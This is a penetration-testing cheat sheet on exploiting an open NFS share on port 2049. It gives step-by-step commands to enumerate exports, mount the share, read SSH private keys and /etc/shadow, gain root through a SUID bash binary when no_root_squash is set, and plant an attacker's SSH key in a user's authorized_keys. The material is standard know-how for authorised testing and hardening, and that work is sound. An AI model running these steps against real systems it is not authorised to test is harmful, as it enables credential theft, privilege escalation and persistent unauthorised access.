# 📁 Port 2049 — NFS is Open

> NFS (Network File System) — if shares are exported with no restrictions, you can read/write files and potentially escalate privileges.

---

## Step 1: Show Exports
```bash
showmount -e <TARGET>
nmap --script nfs-ls,nfs-showmount,nfs-statfs -p2049 <TARGET>
```

## Step 2: Mount the Share
```bash
mkdir /tmp/nfs
mount -t nfs <TARGET>:/<SHARE> /tmp/nfs -o nolock
ls -la /tmp/nfs
```

## Step 3: Look for Sensitive Files
```bash
# SSH keys
cat /tmp/nfs/home/*/.ssh/id_rsa
cat /tmp/nfs/home/*/.ssh/authorized_keys

# Configuration files
find /tmp/nfs -name "*.conf" -o -name "*.cfg" -o -name "*password*" 2>/dev/null

# /etc/shadow (if root share)
cat /tmp/nfs/etc/shadow
```

## Step 4: PrivEsc via NFS (no_root_squash)
If `no_root_squash` is set, you can create SUID binaries:
```bash
# On your machine (as root):
cp /bin/bash /tmp/nfs/tmp/bash
chmod +s /tmp/nfs/tmp/bash

# On the target:
/tmp/bash -p
# You now have root!
```

## Step 5: Write SSH Key
If you can write to a user's home directory:
```bash
# Generate key
ssh-keygen -f nfs_key
# Write it
mkdir -p /tmp/nfs/home/<USER>/.ssh
cp nfs_key.pub /tmp/nfs/home/<USER>/.ssh/authorized_keys
chmod 600 /tmp/nfs/home/<USER>/.ssh/authorized_keys
# Connect
ssh -i nfs_key <USER>@<TARGET>
```

> 📖 **Detailed notes:** [[NFS|Pentest-Notes-Protocols-And-Services-Ports-2049-Nfs]]
